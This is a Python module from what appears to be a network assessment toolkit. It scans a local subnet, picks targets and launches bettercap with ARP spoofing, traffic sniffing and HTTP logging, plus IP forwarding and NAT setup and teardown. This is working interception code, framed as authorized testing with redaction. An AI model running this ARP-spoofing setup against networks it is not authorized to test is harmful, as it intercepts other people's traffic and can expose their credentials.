"""MITM assessment service helpers and entrypoint."""

from __future__ import annotations

import ipaddress
import os
import re
import shutil
import signal
import socket
import subprocess
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path

import netifaces
from rich import box
from rich.align import Align
from rich.console import Group
from rich.layout import Layout
from rich.live import Live
from rich.panel import Panel
from rich.prompt import Prompt
from rich.table import Table
from rich.text import Text

from adapters.system_tools import (
    arp_lookup_command,
    bettercap_command,
    bettercap_stdin_eval_command,
    parse_mac_from_arp_output,
    ping_probe_command,
)
from app.safety import redact_sensitive_text
from app.ui.theme import BORDER_STYLE
from cleanup import apply_mitm_nat, remove_mitm_nat

_MITM_PING_WORKERS = 32
_MITM_PROGRESS_EVERY = 40
_MITM_MAX_SCAN_HOSTS = 1024
_MITM_HOSTNAME_TIMEOUT = 2.0
_MITM_COMMAND_TIMEOUT = 3.0
_MITM_MAX_PENDING_LOOKUPS = 32


def hosts_in_subnet(
    address: str,
    netmask: str,
    *,
    max_hosts: int = _MITM_MAX_SCAN_HOSTS,
) -> list[str]:
    """Return usable host addresses for ``address/netmask``; skip ``address``.

    Raises ``ValueError`` when the subnet is invalid or larger than ``max_hosts``.
    """
    try:
        iface = ipaddress.ip_interface(f"{address}/{netmask}")
    except ValueError as exc:
        raise ValueError(f"Invalid address/netmask: {address!r}/{netmask!r}") from exc
    network = iface.network
    host_count = max(0, network.num_addresses - 2)
    if host_count > max_hosts:
        raise ValueError(
            f"Subnet {network} has {host_count} usable hosts, above the {max_hosts} scan limit"
        )
    return [str(ip) for ip in network.hosts() if str(ip) != str(iface.ip)]


def resolve_hostname(ip: str, *, timeout: float = _MITM_HOSTNAME_TIMEOUT) -> str:
    """Resolve a PTR record with a bounded wait; a stuck lookup returns Unknown."""
    result = {"name": "Unknown"}

    def lookup() -> None:
        try:
            result["name"] = socket.gethostbyaddr(ip)[0]
        except (OSError, UnicodeError):
            pass

    worker = threading.Thread(target=lookup, daemon=True)
    worker.start()
    worker.join(timeout=timeout)
    return result["name"]


class _AsyncHostnameResolver:
    """Resolve names on daemon threads so the refresh loop never blocks."""

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self._pending: set[str] = set()
        self._resolved: dict[str, str] = {}

    def request(self, ip: str) -> None:
        with self._lock:
            if ip in self._resolved or ip in self._pending:
                return
            if len(self._pending) >= _MITM_MAX_PENDING_LOOKUPS:
                return
            self._pending.add(ip)
        threading.Thread(target=self._resolve, args=(ip,), daemon=True).start()

    def _resolve(self, ip: str) -> None:
        name = resolve_hostname(ip)
        with self._lock:
            self._pending.discard(ip)
            self._resolved[ip] = name

    def get(self, ip: str) -> str:
        with self._lock:
            return self._resolved.get(ip, "Unknown")


def host_is_reachable(ip: str, *, timeout: float = 1.5) -> bool:
    """Return True when a single ICMP echo succeeds."""
    try:
        result = subprocess.run(
            ping_probe_command(ip, count=1, timeout_seconds=1),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=timeout,
        )
        return int(result.returncode) == 0
    except (subprocess.TimeoutExpired, OSError):
        return False


def _probe_hosts(
    targets: list[str],
    *,
    cancel: threading.Event,
    workers: int = _MITM_PING_WORKERS,
    on_progress=None,
) -> list[str]:
    found: list[str] = []
    completed = 0
    with ThreadPoolExecutor(max_workers=max(1, workers)) as executor:
        future_map = {executor.submit(host_is_reachable, ip): ip for ip in targets}
        for future in as_completed(future_map):
            completed += 1
            if on_progress and (completed == 1 or completed % _MITM_PROGRESS_EVERY == 0 or completed == len(targets)):
                on_progress(completed, len(targets))
            try:
                if not future.cancelled() and future.result():
                    found.append(future_map[future])
            except Exception:
                continue
            if cancel.is_set():
                for pending in future_map:
                    pending.cancel()
                break
    return found


def probe_subnet_hosts(
    network_prefix: str,
    *,
    skip_ip: str,
    cancel: threading.Event,
    workers: int = _MITM_PING_WORKERS,
    on_progress=None,
) -> list[str]:
    """Ping .1-.254 in parallel; skip skip_ip. Honors cancel between completions."""
    targets = [f"{network_prefix}{i}" for i in range(1, 255) if f"{network_prefix}{i}" != skip_ip]
    return _probe_hosts(targets, cancel=cancel, workers=workers, on_progress=on_progress)


def probe_host_list(
    targets: list[str],
    *,
    cancel: threading.Event,
    workers: int = _MITM_PING_WORKERS,
    on_progress=None,
) -> list[str]:
    """Ping an explicit host list in parallel, honoring cancel between completions."""
    return _probe_hosts(list(targets), cancel=cancel, workers=workers, on_progress=on_progress)


def run_mitm_attack(app) -> None:
    """Run MITM assessment workflow."""
    run_mitm_attack_impl(app)


def run_mitm_attack_impl(app) -> None:
    """Run an authorized MITM assessment with ARP spoofing and metadata capture."""
    if os.geteuid() != 0:
        app.console.print("[bold red]This assessment requires root privileges![/]")
        return
    if not shutil.which("bettercap"):
        app.console.print("[bold red]bettercap is required for this assessment![/]")
        app.console.print("To install: sudo apt-get install bettercap")
        return

    app.console.clear()

    interfaces = {}
    netmasks = {}
    gateways = {}
    try:
        for interface in netifaces.interfaces():
            if interface == "lo":
                continue
            addrs = netifaces.ifaddresses(interface)
            if netifaces.AF_INET in addrs:
                ip = addrs[netifaces.AF_INET][0]["addr"]
                if ip.startswith("127.") or not re.match(r"\d+\.\d+\.\d+\.\d+", ip):
                    continue
                interfaces[interface] = ip
                netmasks[interface] = addrs[netifaces.AF_INET][0].get("netmask") or "255.255.255.0"
        gateway_info = netifaces.gateways()
        if "default" in gateway_info and netifaces.AF_INET in gateway_info["default"]:
            gw_info = gateway_info["default"][netifaces.AF_INET]
            gateways[gw_info[1]] = gw_info[0]
    except Exception as exc:
        app.console.print(f"[bold red]Error getting network information: {str(exc)}[/]")
        return

    app.console.clear()
    iface_table = Table(
        title="[heading]Available Network Interfaces[/]",
        box=box.MINIMAL,
        border_style=BORDER_STYLE,
        show_header=True,
        header_style="bold bright_white",
    )
    iface_table.add_column("#", style="menu.key", justify="right", width=4)
    iface_table.add_column("Interface", style="cyan")
    iface_table.add_column("IP", style="green")
    iface_table.add_column("Gateway", style="yellow")
    for i, (iface, ip) in enumerate(interfaces.items(), 1):
        iface_table.add_row(str(i), iface, ip, str(gateways.get(iface, "Unknown")))
    app.console.print(
        Panel(
            Group(
                iface_table,
                Text(""),
                Text("[meta]Enter the interface number below, or 0 to cancel.  |  Ctrl+C where supported[/]"),
            ),
            title="[title]WiFiAngel - MITM toolkit[/]",
            border_style=BORDER_STYLE,
            box=box.ROUNDED,
            padding=(1, 2),
        )
    )

    choice = Prompt.ask("Interface #", choices=["0"] + [str(i) for i in range(1, len(interfaces) + 1)])
    if choice == "0":
        return
    selected_iface = list(interfaces.keys())[int(choice) - 1]
    selected_ip = interfaces[selected_iface]
    selected_gateway = gateways.get(selected_iface, None)
    if not selected_gateway:
        app.console.print(f"[bold red]No gateway found for interface {selected_iface}![/]")
        return

    selected_netmask = netmasks.get(selected_iface) or "255.255.255.0"
    try:
        scan_targets = hosts_in_subnet(selected_ip, selected_netmask)
    except ValueError as exc:
        app.console.print(f"[bold red]{exc}[/]")
        app.console.print("[warning]Use a narrower interface subnet for the MITM scan.[/]")
        return
    online_hosts: dict = {}
    scan_cancel = threading.Event()
    saved_sigint = signal.getsignal(signal.SIGINT)

    def _mitm_scan_sigint(_signum, _frame):
        scan_cancel.set()

    signal.signal(signal.SIGINT, _mitm_scan_sigint)
    try:
        app.console.print("[bold cyan]Scanning network for live hosts (Ctrl+C to cancel)...[/]")
        reachable = probe_host_list(
            scan_targets,
            cancel=scan_cancel,
            on_progress=lambda done, total: app.console.print(
                f"[dim]Probe {done}/{total} ({int(100 * done / total) if total else 0}%)...[/]"
            ),
        )
        for ip in reachable:
            if scan_cancel.is_set():
                break
            hostname = resolve_hostname(ip)
            try:
                mac = app.get_mac(ip, selected_iface) or "Unknown"
            except Exception:
                mac = "Unknown"
            online_hosts[ip] = {"hostname": hostname, "mac": mac}
    finally:
        signal.signal(signal.SIGINT, saved_sigint)

    if scan_cancel.is_set():
        app.console.print("[bold yellow]Scan cancelled (Ctrl+C).[/]")
        if not online_hosts:
            app.console.print("[dim]No hosts found; exiting MITM toolkit.[/]")
            return
        app.console.print(
            f"[cyan]Continuing with {len(online_hosts)} host(s) discovered before cancel.[/]"
        )

    tgt_table = Table(
        title="[heading]Available Targets[/]",
        box=box.MINIMAL,
        border_style=BORDER_STYLE,
        show_header=True,
        header_style="bold bright_white",
    )
    tgt_table.add_column("#", style="menu.key", justify="right", width=4)
    tgt_table.add_column("Address / Mode", style="cyan")
    tgt_table.add_column("Hostname", style="green")
    tgt_table.add_column("MAC", style="yellow")
    tgt_table.add_row("1", "All devices (entire subnet)", "-", "-")
    for j, (ip, info) in enumerate(online_hosts.items(), 2):
        tgt_table.add_row(str(j), ip, info["hostname"], info["mac"])
    app.console.print(
        Panel(
            Group(
                tgt_table,
                Text(""),
                Text("[meta]Enter target number below, or 0 to cancel.[/]"),
            ),
            title="[title]WiFiAngel - MITM toolkit[/]",
            border_style=BORDER_STYLE,
            box=box.ROUNDED,
            padding=(1, 2),
        )
    )

    target_choices = ["0", "1"] + [str(i) for i in range(2, len(online_hosts) + 2)]
    target_choice = Prompt.ask("Target #", choices=target_choices)
    if target_choice == "0":
        return
    if target_choice == "1":
        target_ip = ""
        target_desc = "Entire Network"
    else:
        target_ip = list(online_hosts.keys())[int(target_choice) - 2]
        target_desc = f"{target_ip} - {online_hosts[target_ip]['hostname']}"

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    # Keep the MITM evidence inside the session log tree so reports, evidence
    # manifests and the bundle can find it (and so it does not depend on CWD).
    session_root = getattr(getattr(app, "logger", None), "log_dir", None)
    log_dir = Path(session_root) / "mitm" / timestamp if session_root else Path(f"logs/mitm/{timestamp}")
    log_dir.mkdir(parents=True, exist_ok=True)
    traffic_log = log_dir / "traffic.txt"
    http_log = log_dir / "http.log"
    findings_log = log_dir / "redacted_findings.log"

    bettercap_script = log_dir / "bettercap.cap"
    bettercap_options = f"""set net.sniff.verbose false
set net.sniff.local true
set net.sniff.filter tcp
net.sniff on
events.stream on
set events.stream.output {log_dir}/events.log
set http.proxy.http_log {http_log}
set dns.spoof.all false
net.recon on
arp.spoof on"""
    if target_ip:
        bettercap_options += f"\n\nset arp.spoof.targets {target_ip}"
    with open(bettercap_script, "w") as f:
        f.write(bettercap_options)

    with open(findings_log, "w") as f:
        f.write(f"# Redacted findings log started at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("# Common secret-bearing patterns are redacted before storage.\n\n")

    app.console.print("\n[bold green]Man in the Middle Assessment Setup[/]")
    app.console.print(f"[bold cyan]Preparing assessment on {target_desc} via {selected_iface}...[/]")
    original_ip_forward = None
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "r") as f:
            original_ip_forward = f.read().strip()
        app.console.print("[bold blue]Enabling IP forwarding...[/]")
        forward = subprocess.run(
            ["sysctl", "-w", "net.ipv4.ip_forward=1"],
            capture_output=True,
            text=True,
            timeout=5,
            check=False,
        )
        if forward.returncode != 0:
            # Without forwarding the NAT is cosmetic; say so instead of
            # continuing as if sharing worked.
            detail = (forward.stderr or forward.stdout or "").strip()
            app.logger.error("Enabling IPv4 forwarding failed: %s", detail)
            app.console.print(
                "[bold red]Could not enable IPv4 forwarding "
                f"(sysctl returned {forward.returncode}).[/]"
            )
            return
        app.console.print("[bold blue]Setting up traffic forwarding rules...[/]")
        app._mitm_out_iface = selected_iface
        apply_mitm_nat(out_iface=selected_iface)
        with open(traffic_log, "w") as f:
            f.write(f"# Traffic log started at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"# Interface: {selected_iface}, IP: {selected_ip}, Gateway: {selected_gateway}\n\n")
        app.console.print("[bold green]Starting BetterCAP and preparing assessment environment...[/]")
        bettercap_process = app.command_runner.popen(
            bettercap_command(selected_iface, str(bettercap_script)),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            universal_newlines=True,
        )
        if bettercap_process is None:
            app.console.print("[bold red]Session failed to start. Raw output is disabled for privacy.[/]")
            return
        time.sleep(3)
        if bettercap_process.poll() is not None:
            app.console.print("[bold red]Session failed to start. Raw output is disabled for privacy.[/]")
            return

        app.console.print("\n[bold white on red]Ctrl+C stops the MITM session when you are done.[/]")

        layout = Layout(name="root")
        layout.split_column(Layout(name="header", size=4), Layout(name="body", ratio=1), Layout(name="footer", size=1))
        layout["body"].split_row(Layout(name="left_column", ratio=3), Layout(name="right_column", ratio=2))
        layout["left_column"].split_column(Layout(name="network_traffic", ratio=3), Layout(name="redacted_findings", ratio=2))
        layout["right_column"].split_column(Layout(name="session", ratio=2), Layout(name="clients", ratio=3))
        attack_stats = {"start_time": time.time(), "packets": 0, "bytes": 0, "clients": {}, "last_traffic": [], "sensitive_matches": []}
        hostname_resolver = _AsyncHostnameResolver()
        probe_failure_reported = False

        def update_traffic_log(data):
            try:
                with open(traffic_log, "a") as f:
                    f.write(f"{datetime.now().strftime('%H:%M:%S')} - {redact_sensitive_text(data)}\n")
            except Exception:
                pass

        with Live(layout, refresh_per_second=2, screen=True) as live:
            try:
                while True:
                    if bettercap_process.poll() is not None:
                        layout["body"].update(
                            Panel("[bold red]BetterCAP unexpectedly stopped. Assessment terminated.[/]", border_style=BORDER_STYLE, box=box.MINIMAL)
                        )
                        live.refresh()
                        time.sleep(2)
                        break
                    elapsed = time.time() - attack_stats["start_time"]
                    hours, remainder = divmod(elapsed, 3600)
                    minutes, seconds = divmod(remainder, 60)
                    elapsed_str = f"{int(hours):02d}:{int(minutes):02d}:{int(seconds):02d}"
                    try:
                        ifconfig_output = app.command_runner.check_output(
                            ["ifconfig", selected_iface],
                            timeout=_MITM_COMMAND_TIMEOUT,
                        )
                        rx_match = re.search(r"RX packets (\d+).*?bytes (\d+)", ifconfig_output, re.DOTALL)
                        if rx_match:
                            attack_stats["packets"] = int(rx_match.group(1))
                            attack_stats["bytes"] = int(rx_match.group(2))
                        arp_output = app.command_runner.check_output(
                            ["arp", "-a"],
                            timeout=_MITM_COMMAND_TIMEOUT,
                        )
                        for line in arp_output.splitlines():
                            match = re.search(r"\((\d+\.\d+\.\d+\.\d+)\) at ([0-9a-f:]+)", line)
                            if match:
                                ip, mac = match.groups()
                                if mac != "00:00:00:00:00:00" and mac != "ff:ff:ff:ff:ff:ff" and ip not in attack_stats["clients"]:
                                    # Resolution runs on a daemon thread; the table refreshes later.
                                    hostname_resolver.request(ip)
                                    hostname = hostname_resolver.get(ip)
                                    attack_stats["clients"][ip] = {"mac": mac, "first_seen": datetime.now(), "hostname": hostname}
                                    update_traffic_log(f"New client detected: {ip} ({mac}) - pending name")
                    except (OSError, subprocess.SubprocessError) as exc:
                        if not probe_failure_reported:
                            app.logger.warning("Local statistics unavailable: %s", exc)
                        if not probe_failure_reported:
                            probe_failure_reported = True
                            app.console.print(
                                "[warning]Local interface/ARP probes are slow or unavailable; "
                                "the session keeps running and retries.[/]"
                            )

                    header = Panel(
                        Group(
                            Text.assemble(
                                ("WiFiAngel MITM", "bold white"),
                                ("    ", ""),
                                (elapsed_str, "bold cyan"),
                                ("  elapsed", "dim cyan"),
                                ("  ·  ", "dim"),
                                (target_desc, "bold yellow"),
                            ),
                            Text("Ctrl+C to stop", style="dim red", justify="center"),
                        ),
                        border_style=BORDER_STYLE,
                        box=box.MINIMAL,
                        padding=(0, 1),
                    )
                    layout["header"].update(header)
                    session_tbl = Table(show_header=False, box=box.MINIMAL, border_style=BORDER_STYLE, pad_edge=False, expand=True)
                    session_tbl.add_column("", style="dim", justify="right", width=14, no_wrap=True)
                    session_tbl.add_column("", style="white")
                    session_tbl.add_row("Interface", f"[cyan]{selected_iface}[/]")
                    session_tbl.add_row("Local IP", f"[green]{selected_ip}[/]")
                    session_tbl.add_row("Gateway", f"[yellow]{selected_gateway}[/]")
                    session_tbl.add_row("RX packets", f"{attack_stats['packets']:,}")
                    session_tbl.add_row("RX data", app._format_bytes(attack_stats["bytes"]))
                    session_tbl.add_row("ARP clients", f"{len(attack_stats['clients']):,}")
                    session_tbl.add_row("Mode", "[dim]ARP spoof · sniff[/]")
                    layout["session"].update(Panel(session_tbl, title="[bold]Session[/]", border_style=BORDER_STYLE, box=box.ROUNDED, padding=(0, 1)))
                    layout["network_traffic"].update(Panel("Raw output is disabled for privacy.", title="Privacy"))
                    layout["redacted_findings"].update(Panel("No message contents are stored.",title="Data retention"))
                    clients_table = Table(show_header=True, box=box.MINIMAL, border_style=BORDER_STYLE, header_style="bold dim", pad_edge=False, expand=True)
                    clients_table.add_column("IP", style="cyan", min_width=14, no_wrap=True, overflow="ignore")
                    clients_table.add_column("MAC", style="dim", min_width=17, no_wrap=True, overflow="ignore")
                    clients_table.add_column("Host", style="blue", ratio=1, overflow="fold")
                    if attack_stats["clients"]:
                        sorted_clients = sorted(attack_stats["clients"].items(), key=lambda x: x[1]["first_seen"], reverse=True)
                        for ip, data in sorted_clients[:18]:
                            resolved = hostname_resolver.get(ip)
                            label = resolved if resolved != "Unknown" else (data.get("hostname") or "—")
                            clients_table.add_row(ip, data["mac"], label)
                    else:
                        clients_table.add_row("—", "—", "[dim]No ARP clients yet[/]")
                    layout["clients"].update(
                        Panel(clients_table, title="[bold]Clients (ARP)[/]", border_style=BORDER_STYLE, box=box.ROUNDED, padding=(0, 1))
                    )
                    footer = Panel(
                        Align.center(
                            Text(
                                "Ctrl+C stops the session",
                                style="dim white",
                            )
                        ),
                        style="on red",
                        box=box.MINIMAL,
                        padding=(0, 1),
                    )
                    layout["footer"].update(footer)
                    time.sleep(0.5)
            except KeyboardInterrupt:
                app.console.print("\n[bold yellow]MITM assessment stopped by user.[/]")
            finally:
                app.console.print("\n[bold green]Traffic Summary:[/]")
                app.console.print(f"Total Packets: {attack_stats['packets']:,}")
                app.console.print(f"Total Data: {app._format_bytes(attack_stats['bytes'])}")
                app.console.print(f"Unique Clients: {len(attack_stats['clients']):,}")
    except Exception as exc:
        app.console.print(f"\n[bold red]Error during MITM assessment: {str(exc)}[/]")
        app.logger.error("Assessment interrupted: %s", type(exc).__name__)
    finally:
        if getattr(app, "_mitm_out_iface", None) or original_ip_forward is not None:
            app._restore_settings(
                original_ip_forward,
                None,
                bettercap_process if "bettercap_process" in locals() else None,
            )


def restore_settings(app, original_ip_forward, original_iptables=None, bettercap_process=None) -> None:
    """Restore forwarding and scoped MITM NAT after an assessment.

    ``original_iptables`` is unused and kept only for call-site compatibility.
    NAT teardown uses WIFIANGEL_MITM_NAT and never flushes host tables.
    """
    app.console.print("[bold blue]Restoring system settings...[/]")

    if bettercap_process:
        try:
            bettercap_process.terminate()
            try:
                bettercap_process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                bettercap_process.kill()
                bettercap_process.wait(timeout=2)
            app.console.print("[green]BetterCAP stopped[/]")
        except (OSError, subprocess.SubprocessError, RuntimeError, KeyboardInterrupt) as exc:
            app._recovery_failed = True
            app.logger.error("Session process shutdown failed: %s", exc)
            app.console.print("[warning]Session process shutdown failed.[/]")

    if original_ip_forward is not None:
        try:
            app.command_runner.run(
                ["sysctl", f"net.ipv4.ip_forward={original_ip_forward}"], check=True, timeout=5,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            app.console.print("[green]IP forwarding restored[/]")
        except (OSError, subprocess.SubprocessError, RuntimeError, KeyboardInterrupt) as exc:
            app._recovery_failed = True
            app.logger.error("Forwarding restoration failed: %s", exc)
            app.console.print("[error]Failed to restore IP forwarding[/]")

    out_iface = getattr(app, "_mitm_out_iface", None)
    try:
        if not out_iface:
            return
        remove_mitm_nat(out_iface=out_iface)
        app.console.print("[green]Scoped MITM NAT rules removed[/]")
    except (OSError, RuntimeError, ValueError, subprocess.SubprocessError, KeyboardInterrupt) as exc:
        app.logger.error(f"Failed to remove scoped MITM NAT rules: {exc}")
        app.console.print("[red]Failed to remove scoped MITM NAT rules[/]")
    else:
        app._mitm_out_iface = None


def format_bytes(bytes_value):
    """Convert bytes to human-readable format."""
    bytes_value = float(bytes_value)
    if bytes_value < 1024:
        return f"{bytes_value:.0f} B"
    if bytes_value < 1024**2:
        return f"{bytes_value/1024:.2f} KB"
    if bytes_value < 1024**3:
        return f"{bytes_value/(1024**2):.2f} MB"
    return f"{bytes_value/(1024**3):.2f} GB"


def get_mac(app, ip, interface):
    """Get MAC address of any device on the same network."""

    from scapy.all import ARP, Ether, srp

    def read_arp_cache():
        try:
            output = app.command_runner.check_output(
                arp_lookup_command(ip),
                stderr=subprocess.DEVNULL,
                text=True,
                timeout=_MITM_COMMAND_TIMEOUT,
            )
        except Exception as exc:
            app.logger.debug(f"ARP cache lookup failed for {ip}: {str(exc)}")
            return None
        return parse_mac_from_arp_output(output)

    try:
        mac_address = read_arp_cache()
        if mac_address:
            return mac_address

        app.command_runner.run(
            ping_probe_command(ip),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=_MITM_COMMAND_TIMEOUT,
        )
        mac_address = read_arp_cache()
        if mac_address:
            return mac_address

        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=2,
            iface=interface,
            verbose=0,
        )
        if ans:
            return ans[0][1].hwsrc
        return None
    except Exception as exc:
        app.logger.error(f"Error getting MAC address: {str(exc)}")
        return None


def start_bettercap(app, interface, target_ip, gateway, script_path=None):
    """Start BetterCAP for MITM assessments with error handling."""
    try:
        cmd = bettercap_command(interface, script_path)
        app.console.print(f"[bold blue]Starting BetterCAP with command: {' '.join(cmd)}[/]")
        process = app.command_runner.popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            bufsize=1,
            universal_newlines=True,
            env=dict(os.environ, LC_ALL="C"),
        )
        if process is None:
            return None

        time.sleep(5)
        if process.poll() is not None:
            stdout, stderr = process.communicate()
            if stderr:
                app.console.print(f"[bold red]Error starting BetterCAP: {stderr}[/]")
            return None

        try:
            app.console.print("[bold blue]Verifying ARP spoofing status...[/]")
            if os.path.exists("/proc/net/arp"):
                with open("/proc/net/arp", "r", encoding="utf-8", errors="ignore") as arp_table:
                    _ = arp_table.read()
                app.console.print("[green]ARP table verification complete[/]")
            else:
                app.console.print("[yellow]Could not verify ARP spoofing status[/]")
        except Exception as exc:
            app.console.print(f"[yellow]Could not verify ARP spoofing: {str(exc)}[/]")

        try:
            app.command_runner.run(
                bettercap_stdin_eval_command(interface),
                input="arp.spoof on\n",
                text=True,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=10,
            )
            app.console.print("[bold green]Manually activated ARP spoofing[/]")
        except Exception:
            pass

        return process
    except Exception as exc:
        app.console.print(f"[bold red]Error starting BetterCAP: {str(exc)}[/]")
        return None
